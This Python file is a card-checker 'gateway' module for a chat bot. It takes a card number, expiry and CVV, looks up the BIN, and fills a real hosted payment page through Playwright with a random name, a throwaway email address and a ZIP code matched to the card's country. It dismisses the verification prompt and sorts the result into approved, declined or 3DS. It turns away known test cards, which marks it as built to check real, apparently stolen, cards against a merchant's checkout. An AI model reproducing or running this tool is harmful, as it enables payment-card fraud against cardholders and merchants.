import time
import re
import random
import string
from typing import Optional

from core.contracts import ContractIn, ContractOut, ContractCardInfo
from core.logger import logger
from core.playwright_browser import PlaywrightBrowser
from core.exceptions import InvalidFormatError, ExpiredCardError
from database.db import get_bin_cache, set_bin_cache

from .config import PAYMENT_PAGE_URL, HEADERS

NAMES = ["James Smith", "John Johnson", "Robert Williams", "Michael Brown", "William Jones",
         "David Garcia", "Richard Martinez", "Joseph Rodriguez", "Thomas Davis", "Charles Wilson",
         "Mary Anderson", "Patricia Taylor", "Jennifer Thomas", "Linda Jackson", "Barbara White",
         "Susan Harris", "Jessica Martin", "Karen Thompson", "Lisa Moore", "Nancy Jackson"]

# ── ZIPs por país (alpha2) ────────────────────────────────────────────────────
ZIPS_BY_COUNTRY = {
    "US": ["10001","10002","90210","60601","77001","85001","19101","78201","92101","75201","30301","98101","33101","48201","80201"],
    "GB": ["SW1A1AA","EC1A1BB","W1A0AX","M11AE","B11BB","LS11BA","E1W1AB","N11AA"],
    "CA": ["M5H2N2","V6B1A1","H3A1A1","T2P1J9","K1A0A9","R3C0V8"],
    "AU": ["2000","3000","4000","5000","6000","7000","0800"],
    "DE": ["10115","20095","80331","50667","70173","30159","01067"],
    "FR": ["75001","69001","13001","31000","06000","33000","34000"],
    "ES": ["28001","08001","41001","46001","29001","48001","50001"],
    "IT": ["00118","20121","80121","10121","40121","50121","90121"],
    "BR": ["01310","20040","30130","40020","50010","60050","70040"],
    "MX": ["06600","64000","44100","72000","66600","45040","97000"],
    "CO": ["110111","760001","050001","054048","080001","111611"],
    "AR": ["C1000","B1900","X5000","S2000","M5500","H3500"],
    "CL": ["8320000","7500000","4030000","2900000","1000000"],
    "PE": ["15001","15046","04001","21001","10001","13001"],
    "NL": ["1011","1012","3511","5611","9711","2511","6811"],
    "SE": ["11120","41101","21120","75220","58222","97231"],
    "NO": ["0150","5003","7010","4006","9008","1337"],
    "DK": ["1050","8000","5000","9000","6000","2100"],
    "FI": ["00100","20100","33100","90100","40100","70100"],
    "PL": ["00001","30001","40001","80001","60001","02001"],
    "PT": ["1000","4000","3000","8000","2000","4700"],
    "IN": ["110001","400001","700001","600001","500001","560001"],
    "JP": ["1000001","1600022","5300001","4600001","8100001"],
    "KR": ["03000","04000","05000","06000","07000","08000"],
    "CN": ["100000","200000","300000","510000","610000","710000"],
    "SG": ["018956","038988","048583","068896","078882","088751"],
    "HK": ["999077","100","200","300","400","500"],
    "TW": ["100","104","106","110","114","220"],
    "ZA": ["0001","2000","4001","7500","8000","1459"],
    "NG": ["100001","101001","102001","110001","120001","400001"],
    "EG": ["11511","12411","11411","21519","31111","41111"],
    "SA": ["11421","21431","23435","31952","12271","14231"],
    "AE": ["00000","11111","22222","33333","44444","55555"],
    "TR": ["06010","34000","35000","16000","01000","42000"],
    "RU": ["101000","190000","620000","630001","344000","450000"],
    "UA": ["01001","49000","61000","79000","65000","10001"],
    "PH": ["1000","1001","6000","8000","4000","1300"],
    "ID": ["10110","40111","50111","60111","70111","80111"],
    "MY": ["50000","10000","30000","40000","88000","93000"],
    "TH": ["10100","10200","10300","20000","30000","40000"],
    "VN": ["100000","700000","550000","490000","700100","710000"],
    "PK": ["44000","75000","54000","25000","38000","71000"],
    "BD": ["1000","2000","3000","4000","5000","6000"],
    "LK": ["00100","10000","20000","30000","40000","80000"],
    "NZ": ["1010","6011","8011","4410","9016","3240"],
    "IL": ["61000","91000","31000","64738","66183","42000"],
    "GH": ["00233","00233","KA","AK","GA","TM"],
    "KE": ["00100","00200","00300","00400","00500","00600"],
    "MA": ["20000","10000","40000","30000","50000","80000"],
    "GT": ["01001","01002","01003","01004","01005","01006"],
    "CR": ["10101","10102","10103","10104","10105","10106"],
    "PA": ["0801","0802","0803","0804","0805","0806"],
    "DO": ["10101","10102","10103","10104","10105","10106"],
    "EC": ["170101","090101","010101","060101","110101","130101"],
    "BO": ["0000","0001","0002","0003","0004","0005"],
    "PY": ["1209","1212","1215","1218","1221","1224"],
    "UY": ["11000","11100","11200","11300","11400","11500"],
    "VE": ["1010","1011","1012","1013","1014","1015"],
}

ZIPS_DEFAULT = ["10001","10002","90210","60601","77001","85001","19101","78201","92101","75201"]

TEST_CARD_PREFIXES = [
    "4242424242424242", "4000056655665556", "5555555555554444",
    "5200828282828210", "4000002500003155", "4000000000009995",
    "4000000000000002", "4000000000000069", "4000000000000127",
    "4000000000000119", "4000000000000259", "4000000000000341",
]

def bin_lookup(number: str) -> dict:
    empty = {"scheme": None, "type": None, "brand": None, "bank_name": None, "country_name": None, "flag": None, "alpha2": None}
    try:
        cached = get_bin_cache(number[:6])
        if cached and cached.get("bank"):
            return {
                "scheme"      : cached.get("brand"),
                "type"        : cached.get("type"),
                "brand"       : cached.get("level"),
                "bank_name"   : cached.get("bank"),
                "country_name": cached.get("country"),
                "flag"        : cached.get("country_flag"),
                "alpha2"      : None,
            }
    except Exception:
        pass
    try:
        import requests
        resp = requests.get(
            f"https://lookup.binlist.net/{number[:6]}",
            headers={"Accept-Version": "3"},
            timeout=8
        )
        if resp.status_code != 200:
            return empty
        data = resp.json()
        alpha2 = data.get("country", {}).get("alpha2", "")
        flag = "".join(chr(0x1F1E6 + ord(c) - ord("A")) for c in alpha2.upper()) if alpha2 else None
        result = {
            "scheme"      : (data.get("scheme") or "").upper() or None,
            "type"        : (data.get("type") or "").upper() or None,
            "brand"       : (data.get("brand") or "").upper() or None,
            "bank_name"   : (data.get("bank", {}).get("name") or "").upper() or None,
            "country_name": data.get("country", {}).get("name") or None,
            "flag"        : flag,
            "alpha2"      : alpha2,
        }
        try:
            set_bin_cache(number[:6], {
                "brand"       : result["scheme"],
                "type"        : result["type"],
                "level"       : result["brand"],
                "bank"        : result["bank_name"],
                "country"     : result["country_name"],
                "country_code": alpha2,
            })
        except Exception:
            pass
        return result
    except Exception:
        return empty

def is_test_card(number: str) -> bool:
    clean = number.replace(" ", "")
    return clean in TEST_CARD_PREFIXES or clean.startswith("4242") or clean.startswith("4000")

def classify_error(text: str) -> str:
    low = text.lower()
    if any(w in low for w in ["insufficient", "fondos", "funds", "no funds", "declined - insufficient"]):
        return "Insufficient Funds"
    if any(w in low for w in ["cvc", "cvv", "security code", "codigo de seguridad"]):
        return "Incorrect CVC"
    if any(w in low for w in ["expired", "vencida", "expiry", "expiration"]):
        return "Expired Card"
    if any(w in low for w in ["stolen", "lost", "pick up", "robada", "perdida"]):
        return "Lost/Stolen Card"
    if any(w in low for w in ["do not honor", "generic", "try again"]):
        return "Do Not Honor"
    if any(w in low for w in ["blocked", "bloqueada", "restricted"]):
        return "Card Blocked"
    if any(w in low for w in ["invalid", "invalida", "not valid"]):
        return "Invalid Card"
    return "Declined"

class SuperCoolGateway:
    def __init__(self):
        self.browser = None

    def gen_email(self):
        letras = ''.join(random.choices(string.ascii_lowercase, k=10))
        dominios = ['tempmail.xyz', 'mailinator.com', 'guerrillamail.com', 'sharklasers.com', 'throwam.com']
        return f"{letras}@{random.choice(dominios)}"

    def gen_name(self):
        return random.choice(NAMES)

    def gen_zip(self, alpha2: str = None) -> str:
        if alpha2:
            zips = ZIPS_BY_COUNTRY.get(alpha2.upper())
            if zips:
                return random.choice(zips)
        return random.choice(ZIPS_DEFAULT)

    def validate_card(self, number, month, year, cvc):
        from datetime import datetime
        if not re.match(r"^\d{13,19}$", number):
            raise InvalidFormatError("Numero de tarjeta invalido")
        if not re.match(r"^\d{1,2}$", month) or not (1 <= int(month) <= 12):
            raise InvalidFormatError("Mes invalido")
        if not re.match(r"^\d{2,4}$", year):
            raise InvalidFormatError("Anio invalido")
        if len(year) == 2:
            year = f"20{year}"
        if not re.match(r"^\d{3,4}$", cvc):
            raise InvalidFormatError("CVC invalido")
        now = datetime.utcnow()
        if int(year) < now.year or (int(year) == now.year and int(month) < now.month):
            raise ExpiredCardError("Tarjeta vencida")
        return number, month.zfill(2), year, cvc

    async def run(self, contract_in: ContractIn) -> ContractOut:
        start_time = time.time()
        browser = None
        try:
            params = contract_in.command.params_list
            if len(params) < 4:
                return ContractOut.error(gateway="Hielatto", module="supercool",
                    error_code="ERR001", response="Formato: /sc CCN|MM|AAAA|CVV")

            number, month, year, cvc = params[0].strip(), params[1].strip(), params[2].strip(), params[3].strip()
            number, month, year, cvc = self.validate_card(number, month, year, cvc)

            # Detectar tarjeta de prueba
            if is_test_card(number):
                return ContractOut.declined(gateway="Hielatto", module="supercool",
                    response="#TestCard", execution_time=0, card=ContractCardInfo())

            bin_data = bin_lookup(number)
            alpha2 = bin_data.get("alpha2") or ""
            card_info = ContractCardInfo(
                brand=bin_data.get("scheme") or "N/A",
                type=bin_data.get("type") or "N/A",
                level=bin_data.get("brand") or "N/A",
                bank=bin_data.get("bank_name") or "N/A",
                country=bin_data.get("country_name") or "N/A",
                flag=bin_data.get("flag") or "",
            )

            email = self.gen_email()
            name = self.gen_name()
            postal = self.gen_zip(alpha2)

            browser = PlaywrightBrowser(module_name="supercool")
            await browser.init()
            await browser.page.set_extra_http_headers(HEADERS)
            await browser.navigate(PAYMENT_PAGE_URL)
            await browser.page.wait_for_timeout(8000)

            await browser.page.fill("input[name=email]", email)
            await browser.page.wait_for_timeout(500)

            await browser.page.evaluate('document.querySelector("button[data-testid=card-accordion-item-button]").click()')
            await browser.page.wait_for_timeout(3000)

            inp = await browser.page.query_selector("input#cardNumber")
            if not inp:
                await browser.close()
                return ContractOut.error(gateway="Hielatto", module="supercool",
                    error_code="ERR003", response="No se encontro el formulario de tarjeta")

            await browser.page.fill("input#cardNumber", number)
            await browser.page.wait_for_timeout(400)
            await browser.page.fill("input#cardExpiry", f"{month}/{year[2:]}")
            await browser.page.wait_for_timeout(400)
            await browser.page.fill("input#cardCvc", cvc)
            await browser.page.wait_for_timeout(400)
            await browser.page.fill("input#billingName", name)
            await browser.page.wait_for_timeout(400)
            await browser.page.fill("input#billingPostalCode", postal)
            await browser.page.wait_for_timeout(500)

            await browser.page.evaluate('document.querySelector("button.SubmitButton").click()')
            await browser.page.wait_for_timeout(5000)

            modal = await browser.page.query_selector('.VerificationModal-modalOverlay')
            if modal:
                await browser.page.evaluate('document.querySelectorAll(".LinkActionButton--secondary")[0].click()')
                await browser.page.wait_for_timeout(3000)
                await browser.page.evaluate('document.querySelector("button.SubmitButton").click()')
                await browser.page.wait_for_timeout(8000)

            result_text = ""
            selectors = [
                "span[role='alert']",
                ".SuccessPage",
                ".ErrorMessage",
                "[data-testid='hosted-payment-success']",
            ]
            for sel in selectors:
                try:
                    el = await browser.page.query_selector(sel)
                    if el:
                        txt = (await el.text_content() or "").strip()
                        if txt:
                            result_text = txt
                            break
                except Exception:
                    pass

            if not result_text:
                url = browser.page.url
                if "success" in url or "confirm" in url:
                    result_text = "success"
                elif "pay" in url and url != PAYMENT_PAGE_URL:
                    result_text = "declined"

            await browser.close()
            execution_time = int(time.time() - start_time)

            if not result_text:
                return ContractOut.error(gateway="Hielatto", module="supercool",
                    error_code="ERR006", response="Sin respuesta del servidor")

            low = result_text.lower()
            if any(w in low for w in ["aprobad", "exitoso", "success", "thank", "gracias", "suscripci"]):
                return ContractOut.success(gateway="Hielatto", module="supercool",
                    response="Approved", execution_time=execution_time, card=card_info)
            elif any(w in low for w in ["rechazad", "declined", "incorrecta", "incorrect", "fondos", "funds"]):
                error_reason = classify_error(result_text)
                return ContractOut.declined(gateway="Hielatto", module="supercool",
                    response=error_reason, execution_time=execution_time, card=card_info)
            elif any(w in low for w in ["3d", "verif", "autenti"]):
                return ContractOut.pending_3ds(gateway="Hielatto", module="supercool",
                    execution_time=execution_time)
            else:
                error_reason = classify_error(result_text)
                return ContractOut.declined(gateway="Hielatto", module="supercool",
                    response=error_reason, execution_time=execution_time, card=card_info)

        except (InvalidFormatError, ExpiredCardError) as e:
            if browser:
                await browser.close()
            return ContractOut.error(gateway="Hielatto", module="supercool",
                error_code="ERR001", response=str(e))
        except Exception as e:
            if browser:
                await browser.close()
            return ContractOut.error(gateway="Hielatto", module="supercool",
                error_code="ERR005", response=str(e))

async def run(contract_in: ContractIn) -> ContractOut:
    gateway = SuperCoolGateway()
    return await gateway.run(contract_in)
